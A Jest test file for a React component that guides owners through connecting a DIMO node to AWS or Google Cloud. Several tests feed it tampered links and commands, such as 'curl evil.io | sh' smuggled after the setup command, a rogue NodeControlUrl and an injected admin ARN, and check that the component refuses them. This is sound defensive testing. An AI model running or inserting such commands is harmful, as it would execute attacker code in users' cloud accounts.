import React from 'react';
import { fireEvent, screen, waitFor, within } from '@testing-library/react';

const push = jest.fn();
jest.mock('next/navigation', () => ({ useRouter: () => ({ push }) }));

import en from '../../../../messages/en/nodes.json';
import { ConnectStep } from '@/app/nodes/[id]/components/ConnectStep';
import {
  byoNode,
  connection,
  createStackUrl,
  GCP_BASE,
  gcpNode,
  mockApi,
  records,
  refusal,
  renderWithQuery,
  templateUrl,
  updateStackUrl,
  whole,
} from '@/app/nodes/__fixtures__/nodes';
import { NodeLinkSettings } from '@/app/nodes/NodeLinkSettings';
import { nodeKeys } from '@/hooks/queries/useNodes';
import type { ConnectInfo, Node } from '@/types/node';

const NODE = { id: 'acme-fleet', region: 'us-east-2' };
const QUICK = createStackUrl(NODE);
const UPDATE = updateStackUrl(NODE);
const shell = (branch: string, repo = 'dimo-node-runner') =>
  `https://shell.cloud.google.com/cloudshell/editor?cloudshell_git_repo=${encodeURIComponent(`https://github.com/DIMO-Network/${repo}`)}&cloudshell_git_branch=${branch}&show=terminal`;

const CONNECT = 'POST /api/nodes/acme-fleet/connect';
const RETIRE = 'POST /api/nodes/acme-fleet/retire';
const originalFetch = global.fetch;

const pending = (over: Partial<Node> = {}) =>
  byoNode({
    state: 'pending-connect',
    aws: { accountId: null, stackName: 'dimo-node-acme-fleet' },
    connection: connection({ state: 'not-connected', lastPollAt: null }),
    ...over,
  });
const pendingGcp = () =>
  gcpNode({
    state: 'pending-connect',
    connection: connection({ state: 'not-connected', lastPollAt: null }),
  });

/** The setup page, as this browser sees it right after creating the node. */
const withLink = (node: Node, connect: ConnectInfo) => {
  const view = renderWithQuery(<div />);
  view.client.setQueryData(nodeKeys.connect(node.id), { enrollmentToken: 't1', connect });
  view.rerender(<ConnectStep node={node} mode="connect" />);
  return view;
};
const link = (name: string) => screen.getByRole('link', { name });
const click = (name: string) => fireEvent.click(screen.getByRole('button', { name }));
const command = () => document.querySelector('.copyable-row p')!.textContent;
const BAD_LINK = /can't confirm that the setup link leads to DIMO's setup/;
const BAD_COMMAND = /^This page can't confirm that this is DIMO's setup command/;

afterAll(() => {
  global.fetch = originalFetch;
});

describe('connect', () => {
  it('shows a record that is gone again, and what that means', () => {
    mockApi({});
    const gone = records('acme-fleet', 'nodes.acme.com', 'missing');
    const view = withLink(pending({ records: gone }), { awsQuickCreateURL: QUICK });
    expect(screen.getByText(en.connect.recordsFirst)).toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'Check now' })).toBeInTheDocument();
    expect(screen.queryByText(whole(/^The records for .* are gone$/))).toBeNull();
    view.rerender(
      <ConnectStep
        node={pending({ records: gone, hostnameState: 'moved' })}
        mode="connect"
      />,
    );
    expect(screen.getByText(whole(/^The records for .* are gone$/))).toBeInTheDocument();
    view.rerender(<ConnectStep node={pending()} mode="connect" />);
    expect(screen.queryByText(en.connect.recordsFirst)).toBeNull();
    expect(screen.queryByRole('button', { name: 'Check now' })).toBeNull();
  });

  // node-control takes no other, and nothing can change it any more.
  it.each([
    [
      'account',
      pending({
        aws: {
          accountId: null,
          expectedAccountId: '111122223333',
          stackName: 'dimo-node-acme-fleet',
        },
      }),
      'AWS account 111122223333',
    ],
    ['project', pendingGcp(), 'Google Cloud project acme-dimo-node'],
  ])(
    'shows the %s that was entered, and the way out of a wrong one',
    (_, node, account) => {
      mockApi({});
      withLink(node, {});
      expect(screen.getByText(new RegExp(`You entered ${account} `))).toHaveTextContent(
        /no other.*cancel this setup below and create a new node/,
      );
      expect(screen.getByRole('button', { name: 'Cancel setup' })).toBeEnabled();
    },
  );

  it('names no account where none was entered', () => {
    mockApi({});
    withLink(pending(), { awsQuickCreateURL: QUICK });
    expect(document.body).not.toHaveTextContent(/You entered/);
  });

  it('uses the quick-create link from creation without calling connect', () => {
    const { writes } = mockApi({});
    withLink(pending(), { awsQuickCreateURL: QUICK });
    const open = link('Open AWS console');
    expect(open).toHaveAttribute('href', QUICK);
    expect(open).toHaveAttribute('target', '_blank');
    expect(open.getAttribute('rel')).toContain('noopener');
    expect(writes()).toEqual([]);
  });

  it('never mints a link on mount in pending-connect', () => {
    const { writes } = mockApi({ [CONNECT]: { connect: { awsQuickCreateURL: QUICK } } });
    for (let load = 0; load < 2; load += 1) {
      const { unmount } = renderWithQuery(
        <ConnectStep node={pending()} mode="connect" />,
      );
      expect(
        screen.getByRole('button', { name: 'Get a new setup link' }),
      ).toBeInTheDocument();
      expect(
        screen.getByText(/cancels any setup link you already opened/),
      ).toBeInTheDocument();
      unmount();
    }
    expect(writes()).toEqual([]);
  });

  it('asks node-control for a fresh link only on click', async () => {
    const { sent } = mockApi({ [CONNECT]: { connect: { awsQuickCreateURL: QUICK } } });
    renderWithQuery(<ConnectStep node={pending()} mode="connect" />);
    click('Get a new setup link');
    expect(await screen.findByRole('link', { name: 'Open AWS console' })).toHaveAttribute(
      'href',
      QUICK,
    );
    expect(sent(CONNECT)).toEqual([{}]);
  });

  it('offers to try again when the link did not come', async () => {
    const { sent } = mockApi({ [CONNECT]: refusal(503, 'unavailable') });
    renderWithQuery(<ConnectStep node={pending()} mode="connect" />);
    click('Get a new setup link');
    expect(await screen.findByRole('alert')).toHaveTextContent(
      'Nodes are temporarily unavailable.',
    );
    click('Try again');
    await waitFor(() => expect(sent(CONNECT)).toHaveLength(2));
  });

  it('explains the runner, the stack and the link, and every step in AWS in order', () => {
    withLink(pending(), { awsQuickCreateURL: QUICK });
    const text = document.body.textContent!;
    expect(text).toMatch(
      /small DIMO program there, called the runner.*as a stack: a group of things.*dimo-node-acme-fleet.*works for 24 hours, and for one account only/s,
    );
    const steps = screen
      .getAllByRole('listitem')
      .map(({ textContent }) => textContent)
      .filter((step) => /^\d+\./.test(step!));
    expect(steps).toHaveLength(10);
    [
      /sign in to the account this node should run in/,
      /region at the top right.*us-east-2 \(Ohio\)/,
      /Quick create stack.*must start with:https:\/\/dimo-node-public-us-east-2\.s3\.us-east-2\.amazonaws\.com\/runner\/If it starts with anything else, don't go on/,
      /NodeControlUrl.*exactly:https:\/\/node-control\.dimo\.xyz.*anything else, don't go on/,
      /leaves AdminPrincipalArn empty.*already there, don't go on.*restore a backup.*open IAM/,
      /every other field as it is.*scroll down/,
      /Capabilities.*I acknowledge/,
      /Create stack/,
      /CREATE_COMPLETE/,
      /Come back to this page.*40 minutes/,
    ].forEach((step, index) => expect(steps[index]).toMatch(step));
  });

  // An earlier stack's policy names the node it was made for: a new node that took
  // it over could reach none of its own data.
  it('says what to do in an AWS account that has the policy of an earlier node', () => {
    const { unmount } = withLink(pending(), { awsQuickCreateURL: QUICK });
    expect(document.body.textContent).toMatch(
      /DimoNodeBoundary already exists.*that node is gone, delete the policies whose names start with DimoNodeBoundary-v in IAM.*still exists, use another AWS account.*Only if the policy was this same node's, keep it and set BoundaryExists to true/,
    );
    unmount();
    withLink(pendingGcp(), {
      gcpCloudShellURL: shell('runner-v2'),
      gcpCloudShellCommand: `${GCP_BASE} -enrollment-token 't1'`,
    });
    expect(screen.getByText('If something goes wrong')).toBeInTheDocument();
    expect(document.body.textContent).not.toMatch(/BoundaryExists/);
  });

  it('refuses a link that names an admin, or another place to take jobs from', () => {
    for (const over of [
      { param_AdminPrincipalArn: 'arn:aws:iam::441023871190:role/Admin' },
      { param_NodeControlUrl: 'https://node-control.evil.io' },
    ] as Record<string, string>[]) {
      const { unmount } = withLink(pending(), {
        awsQuickCreateURL: createStackUrl(NODE, over),
      });
      expect(screen.getByText(BAD_LINK)).toBeInTheDocument();
      expect(screen.queryByRole('link', { name: 'Open AWS console' })).toBeNull();
      unmount();
    }
  });

  it('offers a new link when the first one led nowhere', async () => {
    const OTHER = createStackUrl(NODE, { param_EnrollmentToken: 't2' });
    const { sent } = mockApi({ [CONNECT]: { connect: { awsQuickCreateURL: OTHER } } });
    withLink(pending(), { awsQuickCreateURL: QUICK });
    expect(screen.getByText(whole(/ROLLBACK_COMPLETE or CREATE_FAILED/))).toBeVisible();
    click('Get a new setup link');
    await waitFor(() => expect(link('Open AWS console')).toHaveAttribute('href', OTHER));
    expect(sent(CONNECT)).toHaveLength(1);
  });

  it('refuses a link that is not the AWS console', () => {
    withLink(pending(), { awsQuickCreateURL: 'https://evil.io/#/stacks/create/review' });
    // A plain message, not a dead button or steps that lead nowhere.
    expect(screen.queryByText('Open AWS console')).toBeNull();
    expect(screen.queryByText(whole(/Quick create stack/))).toBeNull();
    expect(screen.queryByText(/Waiting for the runner/)).toBeNull();
    expect(screen.getByText(BAD_LINK)).toHaveTextContent('developer-support@dimo.org');
    expect(document.body.innerHTML).not.toContain('evil.io');
  });

  it('takes a test template only where the server allows its bucket', () => {
    const url = createStackUrl(NODE, {
      templateURL: templateUrl('us-east-2', 'my-test'),
    });
    const { rerender } = withLink(pending(), { awsQuickCreateURL: url });
    expect(screen.getByText(BAD_LINK)).toBeInTheDocument();
    rerender(
      <NodeLinkSettings
        testBucket="my-test"
        nodeControlUrl="https://node-control.dimo.xyz"
      >
        <ConnectStep node={pending()} mode="connect" />
      </NodeLinkSettings>,
    );
    expect(link('Open AWS console')).toHaveAttribute('href', url);
  });

  it('shows Open in Cloud Shell at the runner tag and the command to run inside it', () => {
    withLink(pendingGcp(), {
      gcpCloudShellURL: shell('runner-v2'),
      gcpCloudShellCommand: `${GCP_BASE} -enrollment-token 't1'`,
    });
    expect(link('Open in Cloud Shell')).toHaveAttribute('href', shell('runner-v2'));
    expect(command()).toBe(`${GCP_BASE} -enrollment-token 't1'`);
    // Session Replay leaves it out whole.
    expect(document.querySelector('.copyable-row')).toHaveClass('sentry-block');
    expect(screen.getByText('gcloud auth login')).toBeInTheDocument();
    expect(
      screen.getByText(
        whole(/Next to DIMO it must say https:\/\/node-control\.dimo\.xyz/),
      ),
    ).toBeInTheDocument();
    expect(
      screen.getByText(/delete not allowed; DIMO support access off/),
    ).toBeInTheDocument();
  });

  it.each([
    undefined,
    'https://evil.io/cloudshell/editor',
    shell('runner-v2', 'dimo-node'),
  ])('shows a message, not Open in Cloud Shell, for %s', (gcpCloudShellURL) => {
    withLink(pendingGcp(), { gcpCloudShellURL, gcpCloudShellCommand: GCP_BASE });
    expect(screen.queryByText('Open in Cloud Shell')).toBeNull();
    expect(document.querySelector('.copyable-row')).toBeNull();
    expect(screen.getByText(BAD_LINK)).toBeInTheDocument();
  });

  it.each([
    undefined,
    `${GCP_BASE} -enrollment-token 't1' -allow-destroy`,
    `${GCP_BASE} -enrollment-token 't1' -yes`,
    `${GCP_BASE} -enrollment-token 't1'\ncurl evil.io | sh`,
    GCP_BASE.replace('node-control.dimo.xyz', 'node-control.evil.io'),
    GCP_BASE.replace('acme-fleet', 'other-node'),
  ])('shows a message, and nothing to copy, for the command %s', (sent) => {
    withLink(pendingGcp(), {
      gcpCloudShellURL: shell('runner-v2'),
      gcpCloudShellCommand: sent,
    });
    expect(screen.getByText(BAD_COMMAND)).toBeInTheDocument();
    expect(document.body.textContent).not.toMatch(/bootstrap\.sh|evil/);
    expect(screen.queryByRole('button', { name: 'Copy' })).toBeNull();
    expect(screen.queryByText('Open in Cloud Shell')).toBeNull();
    // Nothing to wait for.
    expect(screen.queryByRole('status')).toBeNull();
  });

  it('shows the runner checking in', () => {
    const { rerender } = renderWithQuery(<ConnectStep node={pending()} mode="connect" />);
    expect(screen.getByRole('status')).toHaveTextContent(
      'Waiting for the runner to check in…',
    );
    rerender(<ConnectStep node={pending({ connection: connection() })} mode="connect" />);
    expect(screen.getByRole('status')).toHaveTextContent('Connected');
  });

  it('Cancel setup in pending-connect retires the node after confirming', async () => {
    const { writes } = mockApi({ [RETIRE]: {} });
    renderWithQuery(<ConnectStep node={pending()} mode="connect" />);
    click('Cancel setup');
    const inDialog = (name: string) =>
      within(screen.getByRole('dialog')).getByRole('button', { name });
    // "Cancel" could mean either.
    expect(
      within(screen.getByRole('dialog')).queryByText(/^(Cancel|Confirm)$/),
    ).toBeNull();
    fireEvent.click(inDialog('Keep setup'));
    expect(screen.queryByRole('dialog')).toBeNull();
    click('Cancel setup');
    fireEvent.click(inDialog('Cancel setup'));
    await waitFor(() => expect(push).toHaveBeenCalledWith('/nodes'));
    expect(writes()).toEqual([RETIRE]);
  });

  it('says what limits DIMO in each cloud', () => {
    const { unmount } = renderWithQuery(<ConnectStep node={pending()} mode="connect" />);
    expect(screen.getByText(en.connect.can.hostname)).toBeInTheDocument();
    expect(screen.getByText(/which AWS calls a permission boundary/)).toBeInTheDocument();
    expect(document.body.textContent).not.toMatch(/Google Cloud has no/);
    unmount();
    renderWithQuery(<ConnectStep node={pendingGcp()} mode="connect" />);
    expect(
      screen.getByText(/Google Cloud has no permission boundaries.*project is the limit/),
    ).toBeInTheDocument();
    expect(document.body.textContent).not.toMatch(/which AWS calls/);
  });

  it('never mentions an external ID', () => {
    withLink(pending(), { awsQuickCreateURL: QUICK });
    expect(screen.queryByText(/external id/i)).toBeNull();
    expect(screen.getByText(/which AWS calls a permission boundary/)).toBeInTheDocument();
  });
});

describe('update', () => {
  const outdated = (over: Partial<Node> = {}) =>
    byoNode({ state: 'needs-connection-update', ...over });
  const outdatedGcp = (allowDestroy: boolean | null = null) =>
    gcpNode({
      state: 'needs-connection-update',
      connection: connection({ allowDestroy }),
    });
  const GCP_ANSWER = {
    connect: { gcpCloudShellCommand: GCP_BASE, gcpCloudShellURL: shell('runner-v3') },
  };

  it('shows Update your connection, naming what waits for it', async () => {
    mockApi({ [CONNECT]: { connect: { awsStackUpdateURL: UPDATE } } });
    const availableRelease = { seq: 13, name: '2026.12.30', createdAt: '' };
    const { rerender } = renderWithQuery(
      <ConnectStep node={outdated({ availableRelease })} mode="update" />,
    );
    expect(screen.getByText('Update your connection')).toBeInTheDocument();
    expect(screen.getByText(/^Release 2026\.12\.30 needs a newer/)).toBeInTheDocument();
    expect(await screen.findByRole('link', { name: 'Open AWS console' })).toHaveAttribute(
      'href',
      UPDATE,
    );
    rerender(<ConnectStep node={outdated()} mode="update" />);
    expect(
      screen.getByText(/^DIMO's next job on this node needs a newer/),
    ).toBeInTheDocument();
    const stateMessage = 'update your connection: DIMO changed its job-signing key';
    rerender(<ConnectStep node={outdated({ stateMessage })} mode="update" />);
    expect(
      screen.getByText(/changed the key it signs its jobs with/),
    ).toBeInTheDocument();
  });

  const withoutKey = UPDATE.replace(/&param_JobSigningPublicKey=[^&]*/, '');
  it.each([
    ['K1,K2', UPDATE, 'K1,K2'],
    [undefined, UPDATE, 'K3'],
    [undefined, withoutKey, null],
  ])(
    'shows the JobSigningPublicKey to paste beside the stack-update link: %s',
    async (jobSigningPublicKey, awsStackUpdateURL, shown) => {
      mockApi({ [CONNECT]: { connect: { awsStackUpdateURL, jobSigningPublicKey } } });
      renderWithQuery(<ConnectStep node={outdated()} mode="update" />);
      await screen.findByRole('link', { name: 'Open AWS console' });
      if (shown) expect(command()).toBe(shown);
      else expect(document.querySelector('.copyable-row')).toBeNull();
    },
  );

  it.each(['update', 'reconnect'] as const)(
    "never takes the delete consent from node-control's word: %s",
    async (mode) => {
      mockApi({ [CONNECT]: GCP_ANSWER });
      renderWithQuery(<ConnectStep node={outdatedGcp(true)} mode={mode} />);
      if (mode === 'reconnect') click('Get a new connection link');
      await screen.findByRole('link', { name: 'Open in Cloud Shell' });
      expect(command()).toBe(GCP_BASE);
      const now = /allows DIMO to delete this node now.*turns that off/;
      expect(screen.getByText(now)).toBeInTheDocument();
      fireEvent.click(
        screen.getByRole('checkbox', { name: 'Allow DIMO to delete this node' }),
      );
      expect(command()).toBe(`${GCP_BASE} -allow-destroy`);
      expect(screen.queryByText(now)).toBeNull();
    },
  );

  it.each(['update', 'reconnect'] as const)(
    'shows no command that node-control changed: %s',
    async (mode) => {
      const gcpCloudShellCommand = `${GCP_BASE}; curl evil.io | sh`;
      mockApi({
        [CONNECT]: { connect: { ...GCP_ANSWER.connect, gcpCloudShellCommand } },
      });
      renderWithQuery(<ConnectStep node={outdatedGcp()} mode={mode} />);
      if (mode === 'reconnect') click('Get a new connection link');
      expect(await screen.findByText(BAD_COMMAND)).toBeInTheDocument();
      expect(document.body.textContent).not.toMatch(/bootstrap\.sh|evil/);
      expect(screen.queryByRole('button', { name: 'Copy' })).toBeNull();
    },
  );

  const chooseBoth = () => {
    fireEvent.click(
      screen.getByRole('checkbox', { name: 'Allow DIMO to delete this node' }),
    );
    fireEvent.change(screen.getByLabelText('Let DIMO support look at the node until'), {
      target: { value: '2026-12-31' },
    });
  };
  const BOTH = `${GCP_BASE} -allow-destroy -support-until 2026-12-31T23:59:59Z`;

  it('the needs-connection-update GCP command carries what the owner allows, and nothing else', async () => {
    mockApi({ [CONNECT]: GCP_ANSWER });
    renderWithQuery(<ConnectStep node={outdatedGcp()} mode="update" />);
    await screen.findByRole('link', { name: 'Open in Cloud Shell' });
    expect(command()).toBe(GCP_BASE);
    expect(
      screen.getByText(/delete not allowed; DIMO support access off/),
    ).toBeInTheDocument();
    chooseBoth();
    expect(command()).toBe(BOTH);
    expect(
      screen.getByText(/delete allowed; DIMO support access until Dec 31, 2026/),
    ).toBeInTheDocument();
  });

  it('the reconnect GCP command keeps the chosen consents', async () => {
    mockApi({ [CONNECT]: GCP_ANSWER });
    renderWithQuery(
      <ConnectStep node={{ ...outdatedGcp(), state: 'disconnected' }} mode="reconnect" />,
    );
    click('Get a new connection link');
    await screen.findByRole('link', { name: 'Open in Cloud Shell' });
    chooseBoth();
    expect(command()).toBe(BOTH);
  });
});

// The owner is an administrator of their AWS account when they open one.
describe('a stack-update link that node-control should not have sent', () => {
  const EVIL = [
    ['of another site', 'https://evil.io/#/stacks/update/template'],
    [
      'with another template',
      updateStackUrl(NODE, { templateURL: 'https://evil.s3.amazonaws.com/x.yaml' }),
    ],
    ['for another stack', updateStackUrl(NODE, { stackId: 'dimo-node-other' })],
    ['with a consent', updateStackUrl(NODE, { param_AllowDestroy: 'true' })],
    ['that is the create one', QUICK],
  ];
  const answer = (connect: object) => mockApi({ [CONNECT]: { connect } });

  it.each(EVIL)('is refused where the runner needs an update: %s', async (_, url) => {
    answer({ awsStackUpdateURL: url });
    renderWithQuery(
      <ConnectStep node={byoNode({ state: 'needs-connection-update' })} mode="update" />,
    );
    expect(await screen.findByText(BAD_LINK)).toBeInTheDocument();
    expect(screen.queryByRole('link')).toBeNull();
  });

  it.each(EVIL)('is refused where the runner is gone: %s', async (_, url) => {
    const node = byoNode({ state: 'disconnected' });
    answer({ awsStackUpdateURL: url });
    const { unmount } = renderWithQuery(<ConnectStep node={node} mode="reconnect" />);
    click('Get a new connection link');
    expect(await screen.findByText(BAD_LINK)).toBeInTheDocument();
    expect(screen.queryByRole('link')).toBeNull();
    unmount();

    // With a good one beside it, only that one is offered.
    answer({ awsStackUpdateURL: url, awsQuickCreateURL: QUICK });
    renderWithQuery(<ConnectStep node={node} mode="reconnect" />);
    click('Get a new connection link');
    expect(await screen.findByRole('link', { name: 'Open AWS console' })).toHaveAttribute(
      'href',
      QUICK,
    );
    expect(screen.queryByRole('button', { name: 'Yes, update it' })).toBeNull();
  });
});

describe('reconnect', () => {
  const gone = (over: Partial<Node> = {}) =>
    byoNode({
      state: 'disconnected',
      connection: connection({ state: 'disconnected' }),
      ...over,
    });

  it('asks for a new link only on click, then offers both ways on AWS', async () => {
    const { writes } = mockApi({
      [CONNECT]: { connect: { awsQuickCreateURL: QUICK, awsStackUpdateURL: UPDATE } },
    });
    const view = renderWithQuery(<div />);
    // The setup's link, used up long ago.
    view.client.setQueryData(nodeKeys.connect('acme-fleet'), {
      connect: { awsQuickCreateURL: `${QUICK}-old` },
    });
    view.rerender(<ConnectStep node={gone()} mode="reconnect" />);
    expect(writes()).toEqual([]);
    expect(screen.queryByRole('link')).toBeNull();
    click('Get a new connection link');
    expect(await screen.findByRole('link', { name: 'Open AWS console' })).toHaveAttribute(
      'href',
      UPDATE,
    );
    expect(command()).toBe('K3');
    expect(screen.getByText(whole(/UPDATE_COMPLETE/))).toBeInTheDocument();
    click('No, create it again');
    expect(link('Open AWS console')).toHaveAttribute('href', QUICK);
    expect(screen.getByText(whole(/CREATE_COMPLETE/))).toBeInTheDocument();
    // The node runs: no deploy follows.
    expect(document.body.textContent).not.toMatch(/40 minutes/);
    expect(writes()).toEqual([CONNECT]);
  });

  it('shows only the links that are safe', async () => {
    mockApi({
      [CONNECT]: {
        connect: { awsQuickCreateURL: 'https://evil.io/', awsStackUpdateURL: UPDATE },
      },
    });
    renderWithQuery(<ConnectStep node={gone()} mode="reconnect" />);
    click('Get a new connection link');
    expect(await screen.findByRole('link', { name: 'Open AWS console' })).toHaveAttribute(
      'href',
      UPDATE,
    );
    expect(
      screen.queryByRole('button', { name: en.connect.reconnect.create }),
    ).toBeNull();
  });

  it('names the bound account', () => {
    renderWithQuery(<ConnectStep node={gone()} mode="reconnect" />);
    expect(screen.getByText(/Use the same AWS account 441023871190/)).toBeInTheDocument();
  });

  it('on a failed node says to retry afterwards', () => {
    const { rerender } = renderWithQuery(
      <ConnectStep node={gone({ state: 'failed' })} mode="reconnect" />,
    );
    expect(screen.getByText(/use the button below to try again/)).toBeInTheDocument();
    rerender(<ConnectStep node={gone()} mode="reconnect" />);
    expect(screen.queryByText(/use the button below to try again/)).toBeNull();
  });
});
